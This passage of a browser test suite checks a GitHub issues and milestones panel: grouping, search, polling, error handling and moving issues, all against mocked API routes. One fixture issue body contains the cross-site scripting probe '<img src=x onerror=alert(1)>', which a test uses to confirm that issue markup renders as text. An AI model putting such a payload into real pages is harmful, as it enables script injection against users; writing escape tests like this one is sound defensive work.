    { number: 7, url: `${REPO}/issues/7`, title: 'Per-route locking', kind: 'issue', state: 'OPEN', updatedAt: '2026-09-01T00:00:00Z' }] } }));
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  await fresh.waitForSelector('#queue-body [data-group="mentioned"] .item:not(.closed) .tag');
  await fresh.locator('#queue-body [data-group="mentioned"] button[title="copy into your queue"]').click();
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  await fresh.waitForSelector('#queue-body .item .tag.issue');
  const tag = rows().locator('.tag.issue');
  assert.equal(await tag.textContent(), 'heal-data-stewards/heal-vlmd-AI-pipeline#7');
  assert.equal(await tag.getAttribute('href'), `${REPO}/issues/7`);
  assert.equal(await rows().locator('button[title="move into a new issue"]').count(), 1);
  await fresh.close();
});

// The Issues tab reads the repository: its open issues by milestone, in the
// owner's order, searchable, each row openable to the issue's body. The
// fixture is a repository on gaurav/prcoder's shape: two releases, two
// buckets, one of them empty, and issues on some.
const ISSUES = {
  milestones: [
    { number: 3, title: 'Not urgent', dueOn: null, description: 'Worth doing eventually.' },
    // Five pull requests closed without merging, which the pie leaves out.
    { number: 1, title: 'v1.0', dueOn: '2026-10-14T00:00:00Z', description: '',
      counts: { pulls: { open: 2, merged: 1, closed: 5 }, issues: { open: 1, closed: 2 } } },
    { number: 4, title: 'Needed soon', dueOn: null, description: '', counts: { pulls: { open: 0, merged: 0, closed: 0 }, issues: { open: 0, closed: 0 } } },
    { number: 2, title: 'v0.1', dueOn: '2026-10-02T00:00:00Z', description: '', counts: { pulls: { open: 1, merged: 0, closed: 0 }, issues: { open: 'x', closed: 2 } } },
  ],
  issues: [
    { number: 58, title: 'Decide what the Issues tab shows', url: 'https://github.com/gaurav/prcoder/issues/58', updatedAt: '2026-10-10T00:00:00Z',
      body: 'Focus on an **upcoming** milestone. See #5 and <img src=x onerror=alert(1)>.\n\n- [ ] a box', milestone: 1, labels: ['enhancement'] },
    { number: 66, title: 'Show whether each linked issue is still open', url: 'https://github.com/gaurav/prcoder/issues/66', updatedAt: '2026-10-09T00:00:00Z',
      body: 'State is the one that changes how a row is read.', milestone: 2, labels: [] },
    { number: 90, title: 'Something for later', url: 'https://github.com/gaurav/prcoder/issues/90', updatedAt: '2026-10-08T00:00:00Z',
      body: '', milestone: 3, labels: ['bug', 'help wanted'] },
    { number: 149, title: 'Add a PRs pane', url: 'https://github.com/gaurav/prcoder/issues/149', updatedAt: '2026-10-07T00:00:00Z',
      body: '', milestone: null, labels: [] },
  ],
  // The fixture PR mentions #7, and /api/issues answers every mention, with
  // its number alone when GitHub did not know it.
  total: 4, listed: 4, repo: 'gaurav/prcoder', mentions: [{ number: 7 }],
};
// A group's line as text, its count badge written `(N)` so a count reads
// apart from a title that ends in a number; the badge itself is plain digits.
const groupsOf = (p) => p.$$eval('#queue-body .fold.milestone', (gs) => gs.map((g) => {
  const line = g.querySelector('h3').cloneNode(true);
  for (const c of line.querySelectorAll('.count')) c.textContent = `(${c.textContent})`;
  return `${g.dataset.group}|${line.textContent.replace(/\s+/g, ' ').trim()}|${g.open ? 'open' : 'closed'}|${g.querySelectorAll('.item').length}`;
}));

// The fixture pull request mentions #7 without closing it, which the PR #N
// tab's Mentions fold draws from this listing; `prIssues` replaces that list.
async function issuesPage(listing = ISSUES, prIssues = null, nameWithOwner = 'gaurav/prcoder') {
  const { fresh, typed, rows } = await refPage(() => ({ json: { ref: null } }));
  if (prIssues) {
    await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner, pr: { ...pr, issues: prIssues } } }));
    const polled = fresh.waitForResponse('**/api/status');
    await fresh.click('#pr-refresh');
    await polled;
  }
  // A milestone's line says how long until it is due, against NOW.
  await fresh.clock.setFixedTime(NOW);
  await fresh.route('**/api/issues', (r) => r.fulfill({ json: listing }));
  const landed = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await landed;
  await fresh.waitForSelector('#queue-body .fold.milestone');
  return { fresh, typed, rows };
}

test('the Issues tab groups the repository\'s open issues by milestone in rank order, the first with issues open', { skip }, async () => {
  const { fresh } = await issuesPage();
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (4)');
  // No milestone first, since those are the issues to triage, then releases
  // soonest first, then the buckets in order; only the first with an issue
  // starts open, and an empty bucket is drawn.
  assert.deepEqual(await groupsOf(fresh), [
    'm:none|No milestone (1) to triage|open|1',
    'm:2|v0.1 (1) due 17 days ago|closed|1', 'm:1|v1.0 (1) 2 PRs 1 merged due 5 days ago|closed|1', 'm:4|Needed soon (0)|closed|0',
    'm:3|Not urgent (1)|closed|1']);
  // No milestone is marked as the pile to triage by its badge alone.
  assert.equal(await fresh.locator('[data-group="m:none"].untriaged summary .triage').textContent(), 'to triage');
  assert.equal(await fresh.locator('#queue-body .fold.untriaged').count(), 1, 'and nothing else is');
  // Every group's name, No milestone's too, is bold and larger than the rest
  // of its line, so the groups stand out among the rows.
  const face = async (sel) => [await styleOf(fresh, sel, 'font-weight'), await styleOf(fresh, sel, 'font-size')];
  for (const g of ['m:none', 'm:3']) {
    assert.deepEqual(await face(`[data-group="${g}"] summary .group-name`), ['600', '14px'], g);
    assert.deepEqual(await face(`[data-group="${g}"] summary .count`), ['400', '12px'], g);
  }
  // The count is a badge right after the title, then the pull requests open
  // on the milestone, the pie of what GitHub has merged or closed of all of
  // it, the pull requests merged, and the due date, in full on hover.
  const v1 = fresh.locator('[data-group="m:1"] summary h3');
  assert.deepEqual(await v1.evaluate((e) => [...e.children].map((c) => c.className)), ['group-name', 'count', 'other-kind', 'breakdown', 'merged', 'due overdue']);
  assert.equal(await v1.locator('.count').textContent(), '1');
  assert.equal(await v1.locator('.count').getAttribute('title'), '1 open issue listed');
  // The pie is a button to the breakdown, its figure the tooltip.
  assert.equal(await v1.locator('.breakdown').getAttribute('title'), '3 of 6 done: 1 pull request merged, 2 issues closed');
  assert.equal(await v1.locator('.breakdown .mark').evaluate((m) => m.style.getPropertyValue('--p')), '0.5');
  assert.equal(await v1.locator('.other-kind').textContent(), '2 PRs');
  assert.equal(await v1.locator('.other-kind').getAttribute('title'), '2 open pull requests on this milestone on GitHub');
  assert.equal(await v1.locator('.merged').textContent(), '1 merged');
  assert.equal(await v1.locator('.merged').getAttribute('title'), '1 pull request merged into this milestone');
  assert.equal(await v1.locator('.due').getAttribute('title'), 'Wednesday, October 14, 2026');
  assert.equal(await fresh.locator('[data-group="m:4"] summary .count.none').textContent(), '0', 'an empty one\'s badge is fainter');
  assert.equal(await fresh.locator('[data-group="m:4"] summary .mark').count(), 0, 'and a milestone that never held anything has no pie');
  assert.equal(await fresh.locator('[data-group="m:2"] summary .mark').count(), 0, 'nor one whose counts are not numbers');
  assert.equal(await fresh.locator('[data-group="m:2"] summary :is(.other-kind, .merged)').count(), 0, 'nor any of its figures');
  assert.equal(await fresh.locator('[data-group="m:4"] summary :is(.other-kind, .merged)').count(), 0, 'and a figure of 0 is left out');
  assert.equal(await fresh.locator('[data-group="m:3"] summary .mark').count(), 0, 'nor one without counts');
  // GitHub did not know the mention, so the PR #N tab says so, dimmed -- from
  // the listing already read, with no second ask.
  const asks = [];
  await fresh.route('**/api/issues', (r) => { asks.push(1); return r.fulfill({ json: ISSUES }); });
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  assert.equal(await fresh.locator('[data-group="mentioned"] .item.closed .text').textContent(), 'not found on GitHub');
  assert.equal(asks.length, 0, 'the listing on hand was asked about this pull request');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  assert.equal(await fresh.locator('[data-group="m:4"] .empty').textContent(), 'no open issues');
  assert.equal(await fresh.locator('[data-group="m:3"] summary a').getAttribute('href'), 'https://github.com/gaurav/prcoder/milestone/3');
  assert.equal(await fresh.locator('[data-group="m:3"] summary a').getAttribute('title'), 'Worth doing eventually.');
  // In the line's own colour the link was one nobody found.
  const colour = (sel) => fresh.locator(sel).evaluate((e) => getComputedStyle(e).color);
  assert.notEqual(await colour('[data-group="m:3"] summary a'), await colour('[data-group="m:3"] summary'), 'the title looks like a link');
  // A row: the number as a link, the title, the labels as plain chips.
  const row = fresh.locator('[data-group="m:3"] .item');
  assert.equal(await row.locator('.tag.issue').getAttribute('href'), 'https://github.com/gaurav/prcoder/issues/90');
  assert.equal(await row.locator('.text').textContent(), 'Something for later');
  assert.deepEqual(await row.locator('.tag.label').allTextContents(), ['bug', 'help wanted']);
  // A group closed or opened by hand stays so through a repaint: leaving the
  // tab and coming back rebuilds it from a fresh listing. A milestone that
  // listing has and the first did not (m:10) starts closed with the rest.
  await fresh.locator('[data-group="m:none"] summary .count').click();
  await fresh.locator('[data-group="m:1"] summary .count').click();
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  await fresh.route('**/api/issues', (r) => r.fulfill({ json: { ...ISSUES,
    milestones: [...ISSUES.milestones, { number: 10, title: 'v2.0', dueOn: '2026-12-01T00:00:00Z', description: '' }] } }));
  const again = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await again;
  await fresh.waitForSelector('[data-group="m:10"]');
  assert.deepEqual((await groupsOf(fresh)).map((g) => g.split('|').slice(0, 3).join(' ')), [
    'm:none No milestone (1) to triage closed', 'm:2 v0.1 (1) due 17 days ago closed',
    'm:1 v1.0 (1) 2 PRs 1 merged due 5 days ago open', 'm:10 v2.0 (0) due in 1 month closed', 'm:4 Needed soon (0) closed', 'm:3 Not urgent (1) closed']);
  await fresh.close();
});

// An open issue on a closed milestone is drawn in that milestone's group,
// which says it is closed: it is counted on the tab, so it has to be somewhere.
test('an open issue on a closed milestone has a group of its own, marked closed', { skip }, async () => {
  const { fresh } = await issuesPage({ ...ISSUES,
    milestones: [...ISSUES.milestones, { number: 9, title: 'v0.0', dueOn: '2026-09-01T00:00:00Z', description: '', closed: true }],
    issues: [...ISSUES.issues, { number: 30, title: 'Left over', url: 'https://github.com/gaurav/prcoder/issues/30', updatedAt: '2026-10-01T00:00:00Z',
      body: '', milestone: 9, labels: [] }],
    total: 5, listed: 5 });
  assert.equal((await groupsOf(fresh))[1], 'm:9|v0.0 (1) due 1 month ago closed|closed|1');
  await fresh.locator('[data-group="m:9"] summary .count').click();
  assert.equal(await fresh.locator('[data-group="m:9"] .item .text').textContent(), 'Left over');
  // Nothing is moved onto it: its line takes no drop, and in an opened row it
  // is listed only for the row on it, and cannot be picked.
  assert.equal(await dropRow(fresh, '[data-group="m:9"] summary', ISSUE_DRAG, 58), false, 'a closed milestone takes no drop');
  await fresh.locator('[data-group="m:9"] .item .disclose').click();
  const pick = fresh.locator('[data-group="m:9"] .issue-body select.milestone');
  assert.equal(await pick.inputValue(), 'v0.0');
  assert.equal(await pick.locator('option[value="v0.0"]').textContent(), 'v0.0 (closed)');
  assert.equal(await pick.locator('option[value="v0.0"]').isDisabled(), true);
  await fresh.locator('[data-group="m:none"] .item .disclose').click();
  assert.equal(await fresh.locator('[data-group="m:none"] .issue-body select.milestone option[value="v0.0"]').count(), 0, 'and not offered to a row on another');
  await fresh.close();
});

test('searching the issues narrows the rows, opens the groups with a match, and counts them on the tab', { skip }, async () => {
  const { fresh } = await issuesPage();
  const search = fresh.locator('#queue-search');
  await search.fill('row is read');
  // A group with nothing matching, the mentions or a milestone, drops out of
  // the tab altogether, rather than saying it has no open issues.
  assert.deepEqual(await groupsOf(fresh), ['m:2|v0.1 (1) due 17 days ago|open|1']);
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (1)');
  await search.fill('zzz');
  assert.deepEqual(await groupsOf(fresh), []);
  assert.equal(await fresh.locator('#queue-body .issue-groups .empty').textContent(), 'No open issues match.');
  await search.fill('#149');
  assert.deepEqual(await groupsOf(fresh), ['m:none|No milestone (1) to triage|open|1']);
  // A poll that brings news holds off while the search box has focus, so
  // its text and caret survive; the news lands with the next repaint.
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-search');
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder',
    queue: [{ text: 'news', done: false, issue: null, deleted: false }] } }));
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.evaluate(() => document.getElementById('pr-refresh').click());
  await polled;
  await fresh.waitForTimeout(200);
  assert.equal(await search.inputValue(), '#149');
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-search');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="local"]').textContent(), 'Local (0)', 'held back');
  // Cleared, the groups go back to what was chosen.
  await search.fill('');
  assert.deepEqual((await groupsOf(fresh)).map((g) => g.split('|')[2]), ['open', 'closed', 'closed', 'closed', 'closed']);
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (4)');
  await fresh.close();
});

// The search box is drawn before the listing lands, so a query can be half
// typed when it does; the listing goes into the groups and leaves the box be.
test('the listing landing keeps the search box\'s focus and what is typed in it', { skip }, async () => {
  const { fresh } = await refPage(() => ({ json: { ref: null } }));
  let release;
  const held = new Promise((r) => { release = r; });
  await fresh.route('**/api/issues', async (r) => { await held; return r.fulfill({ json: ISSUES }); });
  const landed = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  const search = fresh.locator('#queue-search');
  await search.pressSequentially('row');
  release();
  await landed;
  await fresh.waitForSelector('#queue-body .fold.milestone');
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-search');
  await fresh.keyboard.type(' is');
  assert.equal(await search.inputValue(), 'row is');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (1)');
  await fresh.close();
});

// The Issues tab has the row the PRs tab and the History column have: the search, ⟳,
// and under the groups when the listing was read, `updating…` while a read is out.
test('the Issues tab says when it was read, and ⟳ reads again', { skip }, async () => {
  const { fresh } = await issuesPage();
  const note = fresh.locator('#queue-body .issue-groups .pull-note');
  assert.equal(await note.textContent(), 'Read just now');
  let release;
  const held = new Promise((r) => { release = r; });
  const asked = [];
  await fresh.route('**/api/issues', async (r) => { asked.push(1); await held; return r.fulfill({ json: ISSUES }); });
  await fresh.locator('#queue-body .pull-controls .issue-reload').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .issue-groups .pull-note')?.textContent.includes('updating'));
  assert.equal(await fresh.locator('#queue-search').count(), 1, 'the search box is still there');
  release();
  await fresh.waitForFunction(() => !document.querySelector('#queue-body .issue-groups .pull-note')?.textContent.includes('updating'));
  assert.deepEqual(asked, [1]);
  assert.equal(await note.textContent(), 'Read just now');
  await fresh.close();
});

// The issues are read once, three seconds after the first status, so the
// count is on the tab before a visit; a visit then reads again, as every
// visit does. A read that fails behind another tab leaves `?` and no toast,
// and is not tried again until a visit asks.
test('the Issues count is read once a few seconds after the first status, and a visit reads again', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const asked = [];
  await fresh.route('**/api/issues', (r) => { asked.push(1); return r.fulfill({ json: ISSUES }); });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  // Paused a moment ahead of the real clock (pauseAt cannot go back), so the
  // page-open timer runs only when the test says.
  await fresh.clock.pauseAt(Date.now() + 500);
  const label = () => fresh.locator('#queue-body .tab[data-tab="issues"]').textContent();
  assert.equal(await label(), 'Issues (…)', 'nothing read yet');
  const read = fresh.waitForResponse('**/api/issues');
  await fresh.clock.runFor(3000);
  await read;
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="issues"]')?.textContent === 'Issues (4)');
  assert.deepEqual(asked, [1]);
  assert.equal(await fresh.locator('#queue-body .issues-pane').count(), 0, 'with the tab not showing');
  await fresh.clock.runFor(60_000);
  assert.deepEqual(asked, [1], 'once');
  const again = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await again;
  assert.deepEqual(asked, [1, 1], 'the visit reads again');
  assert.equal((await groupsOf(fresh))[0], 'm:none|No milestone (1) to triage|open|1', 'the folds were seeded from the real listing');
  await fresh.close();
});

// The page-open read of the pull requests keeps the same rule: nobody opened
// the tab, so a failure is `?` on the strip, and the visit's read says why.
// Until 2026-11-17 it toasted on load.
test('a PRs read that fails as the page opens leaves ? and says nothing until a visit asks', { skip }, async () => {
  const fresh = await newPage();
  let fail = true;
  await fresh.route('**/api/pulls', (r) => (fail
    ? r.fulfill({ status: 500, json: { error: 'gh: API rate limit exceeded' } }) : r.fulfill({ json: EMPTY_PULLS })));
  const read = fresh.waitForResponse('**/api/pulls');
  await fresh.reload();
  await read;
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent === 'PRs (?)');
  const toasted = () => fresh.evaluate(() => (document.getElementById('toast').hidden ? '' : document.getElementById('toast').textContent));
  assert.doesNotMatch(await toasted(), /rate limit/, 'nobody asked, so no toast');
  const again = fresh.waitForResponse('**/api/pulls');
  await fresh.locator('#queue-body .tab[data-tab="pulls"]').click();
  await again;
  await fresh.waitForFunction(() => !document.getElementById('toast').hidden && document.getElementById('toast').textContent.includes('rate limit'));
  const note = fresh.locator('#queue-body .pull-groups .empty');
  assert.match(await note.textContent(), /Could not read the repository's pull requests: gh: API rate limit exceeded/);
  fail = false;
  await note.locator('button', { hasText: 'try again' }).click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent === 'PRs (0)');
  await fresh.close();
});

test('an Issues read that fails behind another tab leaves ? and says nothing until a visit asks', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const asked = [];
  await fresh.route('**/api/issues', (r) => { asked.push(1); return r.fulfill({ status: 500, json: { error: 'gh: API rate limit exceeded' } }); });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  // Paused a moment ahead of the real clock (pauseAt cannot go back), so the
  // page-open timer runs only when the test says.
  await fresh.clock.pauseAt(Date.now() + 500);
  const read = fresh.waitForResponse('**/api/issues');
  await fresh.clock.runFor(3000);
  await read;
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="issues"]')?.textContent === 'Issues (?)');
  // The reload's own notice may be up; the failure is not.
  assert.doesNotMatch(await fresh.evaluate(() => document.getElementById('toast').hidden ? '' : document.getElementById('toast').textContent), /rate limit/, 'nobody asked, so no toast');
  await fresh.clock.runFor(60_000);
  assert.deepEqual(asked, [1], 'not tried again on its own');
  const again = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await again;
  await fresh.waitForFunction(() => !document.getElementById('toast').hidden);
  assert.match(await fresh.locator('#toast').textContent(), /rate limit/, 'the visit\'s own read says why');
  await fresh.close();
});

// A poll is not a visit: once a visit's read has failed with no listing to
// keep, the minute's poll and every return to the browser tab left it alone.
// Until 2026-11-23 each one read up to five pages again and toasted the same
// error, for as long as the tab stayed up.
test('a failed Issues read is not tried again by every poll', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  await fresh.clock.pauseAt(Date.now() + 500);
  const asked = [];
  await fresh.route('**/api/issues', (r) => { asked.push(1); return r.fulfill({ status: 500, json: { error: 'gh: API rate limit exceeded' } }); });
  const failed = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await failed;
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="issues"]')?.textContent === 'Issues (?)');
  for (const tab of ['issues', 'pr']) {
    if (tab === 'pr') {
      // The PR #N tab's visit is a visit, and tries again.
      const again = fresh.waitForResponse('**/api/issues');
      await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
      await again;
    }
    const before = asked.length;
    const polled = fresh.waitForResponse('**/api/status');
    await fresh.clock.runFor(60_000);
    await polled;
    await fresh.waitForTimeout(200);
    assert.equal(asked.length, before, `the poll on the ${tab} tab left the failure for a visit`);
  }
  await fresh.close();
});

// A poll that lands while a visit's read is out does not queue a second read
// behind it: the one out was asked about the same pull request.
test('a poll during the first Issues read does not ask for a second', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  await fresh.clock.pauseAt(Date.now() + 500);
  let release;
  const held = new Promise((r) => { release = r; });
  const asked = [];
  await fresh.route('**/api/issues', async (r) => { asked.push(1); await held; return r.fulfill({ json: ISSUES }); });
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .issue-groups') !== null);
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.clock.runFor(60_000);
  await polled;
  await fresh.waitForTimeout(200);
  release();
  await fresh.waitForSelector('#queue-body .fold.milestone');
  await fresh.waitForTimeout(200);
  assert.deepEqual(asked, [1]);
  await fresh.close();
});

// A first listing that fails says so on the tab once the toast has gone,
// rather than reading as if it were still loading, and can be asked for again.
test('a first listing that fails says so on the tab, and tries again', { skip }, async () => {
  const { fresh } = await refPage(() => ({ json: { ref: null } }));
  await fresh.route('**/api/issues', (r) => r.fulfill({ status: 500, json: { error: 'gh: API rate limit exceeded' } }));
  const failed = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await failed;
  const note = fresh.locator('#queue-body .issue-groups .empty');
  await fresh.waitForFunction(() => document.querySelector('#queue-body .issue-groups .empty')?.textContent.includes('Could not'));
  assert.match(await note.textContent(), /Could not read the repository's issues: gh: API rate limit exceeded/);
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (?)');
  await fresh.route('**/api/issues', (r) => r.fulfill({ json: ISSUES }));
  await note.locator('button', { hasText: 'try again' }).click();
  await fresh.waitForSelector('#queue-body .fold.milestone');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="issues"]').textContent(), 'Issues (4)');
  await fresh.close();
});

// What starts open is chosen from every issue, not from what a query typed
// before the listing came lets through: #90 is on Not urgent, but No
// milestone is still the group to focus on once the search is cleared.
test('a query typed before the listing lands does not choose which group starts open', { skip }, async () => {
  const { fresh } = await refPage(() => ({ json: { ref: null } }));
  let release;
  const held = new Promise((r) => { release = r; });
  await fresh.route('**/api/issues', async (r) => { await held; return r.fulfill({ json: ISSUES }); });
  const landed = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await fresh.locator('#queue-search').fill('#90');
  release();
  await landed;
  await fresh.waitForSelector('#queue-body .fold.milestone');
  await fresh.locator('#queue-search').fill('');
  assert.deepEqual((await groupsOf(fresh)).map((g) => `${g.split('|')[0]} ${g.split('|')[2]}`), [
    'm:none open', 'm:2 closed', 'm:1 closed', 'm:4 closed', 'm:3 closed']);
  await fresh.close();
});

test('an issue row opens to its body through the description renderer, with Open on GitHub under it', { skip }, async () => {
  const { fresh, typed } = await issuesPage();
  await fresh.locator('[data-group="m:1"] summary .count').click();
  const row = fresh.locator('[data-group="m:1"] .item');
  assert.equal(await row.locator('.disclose').getAttribute('aria-expanded'), 'false');
  await row.locator('.disclose').click();
  const body = fresh.locator('[data-group="m:1"] .issue-body');
  assert.equal(await body.locator('p').first().textContent(), 'Focus on an upcoming milestone. See #5 and <img src=x onerror=alert(1)>.');
  assert.equal(await body.locator('strong').textContent(), 'upcoming');
  assert.equal(await body.locator('img').count(), 0, 'markup in an issue is text');
  assert.equal(await body.locator('a', { hasText: '#5' }).getAttribute('href'), 'https://github.com/gaurav/prcoder/issues/5');
  assert.equal(await body.locator('.task input').isDisabled(), true, 'an issue\'s box is GitHub\'s to tick');
  assert.equal(await body.locator('.task input').getAttribute('aria-label'), await body.locator('.task > span').textContent(), 'a disabled box is named by its line too');
  assert.equal(await body.locator('.task').getAttribute('title'), 'tick this on GitHub itself', 'said on the row, where a hover shows it');
  const out = body.locator('.open-issue');
  assert.equal(await out.textContent(), 'Open on GitHub');
  assert.equal(await out.getAttribute('href'), 'https://github.com/gaurav/prcoder/issues/58');
  assert.equal(await out.getAttribute('target'), '_blank');
  assert.equal(await fresh.locator('[data-group="m:1"] .disclose').getAttribute('aria-expanded'), 'true');
  assert.equal(await fresh.locator('[data-group="m:1"] summary .count').textContent(), '1', 'an open row is still one issue');
  // ▶ types the title with its link, unsent, and the queue is untouched.
  await row.locator('button[title^="type into the coding agent"]').click();
  assert.deepEqual(typed, ['Decide what the Issues tab shows (https://github.com/gaurav/prcoder/issues/58)']);
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="local"]').textContent(), 'Local (0)');
  // ↓ copies it into Local, tagged.
  await row.locator('button[title="copy into your queue"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="local"]')?.textContent === 'Local (1)');
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  assert.equal(await fresh.locator('#queue-body .item .tag.issue').textContent(), '#58');
  // Closed again from the row, the body goes.
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  await fresh.waitForSelector('[data-group="m:1"] .issue-body');
  await fresh.locator('[data-group="m:1"] .disclose').click();
  assert.equal(await fresh.locator('[data-group="m:1"] .issue-body').count(), 0);
  await fresh.close();
});

/**
 * A row's drag dropped onto `sel`, as the row's dragstart would carry it:
 * Playwright cannot start a native drag, but a DragEvent with a DataTransfer
 * reaches the same dragover and drop handlers. True when dragover took it,
 * which is what lets a real drop happen at all.
 */
const dropRow = (page, sel, type, number) => page.evaluate(([sel, type, number]) => {
  const dataTransfer = new DataTransfer();
  dataTransfer.setData(type, String(number));
  const at = document.querySelector(sel);
  const over = new DragEvent('dragover', { dataTransfer, bubbles: true, cancelable: true });
  at.dispatchEvent(over);
  at.dispatchEvent(new DragEvent('drop', { dataTransfer, bubbles: true, cancelable: true }));
  return over.defaultPrevented;
}, [sel, type, number]);
const ISSUE_DRAG = 'application/x-prcoder-issue';
const PULL_DRAG = 'application/x-prcoder-pull';

// A row moved in the queue changes what is on two milestones, as the viewer's
// own move does: the viewer reads what it shows again from GitHub, and the
// line's pie its counts, rather than showing the lists from before the move.
test('a move in the Issues tab reads the milestone viewer\'s list and the milestones again', { skip }, async () => {
  const { fresh } = await issuesPage();
  await fresh.waitForSelector(`${ML}[data-listed]`);
  await openViewer(fresh);
  await fresh.waitForSelector('#pr-body .ms-row');
  await fresh.route('**/api/issue/milestone', (r) => r.fulfill({ json: { ok: true } }));
  const freshRead = (path) => (r) => r.url().endsWith(path) && r.postDataJSON()?.fresh === true;
  const view = fresh.waitForRequest(freshRead('/api/milestone'), { timeout: 5000 });
  const list = fresh.waitForRequest(freshRead('/api/milestones'), { timeout: 5000 });
  assert.equal(await dropRow(fresh, '[data-group="m:3"] summary', ISSUE_DRAG, 58), true);
  await Promise.all([view, list]);
  assert.deepEqual(fresh.milestoneAsks.at(-1), { number: null, fresh: true }, 'what the viewer shows, read again');
  await fresh.close();
});

// The one write the Issues tab makes: a row dragged onto a group, or its
// milestone picked in the opened row. The route is mocked; the move is the POST
// it gets and the listing being read again after.
test('a milestone picked in an opened row is written by Move, and the keyboard stays in the group', { skip }, async () => {
  const { fresh } = await issuesPage();
  const moves = [];
  await fresh.route('**/api/issue/milestone', (r) => { moves.push(r.request().postDataJSON()); return r.fulfill({ json: { ok: true } }); });
  await fresh.locator('[data-group="m:1"] summary .count').click();
  await fresh.locator('[data-group="m:1"] .item .disclose').click();
  const opened = (group) => fresh.locator(`[data-group="${group}"] .issue-body select.milestone`);
  const moveBtn = (group) => fresh.locator(`[data-group="${group}"] .move-to button`);
  const moved = (milestone) => fresh.route('**/api/issues', (r) => r.fulfill({ json: { ...ISSUES,
    issues: ISSUES.issues.map((i) => (i.number === 58 ? { ...i, milestone } : i)) } }));
  assert.deepEqual(await opened('m:1').locator('option').allTextContents(), ['No milestone', 'v0.1', 'v1.0', 'Needed soon', 'Not urgent']);
  assert.equal(await opened('m:1').inputValue(), 'v1.0');
  assert.equal(await moveBtn('m:1').isDisabled(), true);
  // Changing the select writes nothing: an arrow key on a closed one fires
  // change on Linux and Windows. Stepping back disables Move again.
  await opened('m:1').selectOption('Not urgent');
  assert.equal(await moveBtn('m:1').isDisabled(), false);
  await opened('m:1').selectOption('v1.0');
  assert.equal(await moveBtn('m:1').isDisabled(), true);
  await opened('m:1').selectOption('Needed soon');
  assert.deepEqual(moves, []);
  // Move writes it once. The row goes to its new group, which stays folded,
  // and the focus to the line of the one it has left empty.
  await moved(4);
  await moveBtn('m:1').click();
  await fresh.waitForSelector('[data-group="m:4"] .item[data-issue="58"]', { state: 'attached' });
  await fresh.waitForFunction(() => document.activeElement?.matches?.('[data-group="m:1"] > summary'));
  assert.deepEqual(moves, [{ number: 58, milestone: 'Needed soon' }]);
  assert.equal(await fresh.locator('[data-group="m:4"]').evaluate((d) => d.open), false);
  await fresh.locator('[data-group="m:4"] summary .count').click();
  assert.equal(await opened('m:4').inputValue(), 'Needed soon');
  // Off a milestone altogether is null.
  await moved(null);
  await opened('m:4').selectOption('');
  await moveBtn('m:4').click();
  await fresh.waitForSelector('[data-group="m:none"] .item[data-issue="58"]');
  assert.deepEqual(moves.at(-1), { number: 58, milestone: null });
  // Dropped onto a group's line, the row moves there; a pull request's row is
  // not taken, since it is not an issue (until 2026-10-21 any drop threw).
  // A timeout, so a drop that never reaches the move fails here rather than hanging.
  await moved(3);
  assert.equal(await dropRow(fresh, '[data-group="m:3"] summary', ISSUE_DRAG, 58), true);
  await until('the drop\'s write', () => moves.length === 3);
  assert.deepEqual(moves.at(-1), { number: 58, milestone: 'Not urgent' });
  assert.equal(await dropRow(fresh, '[data-group="m:3"] summary', PULL_DRAG, 12), false, 'a pull request is not dropped here');
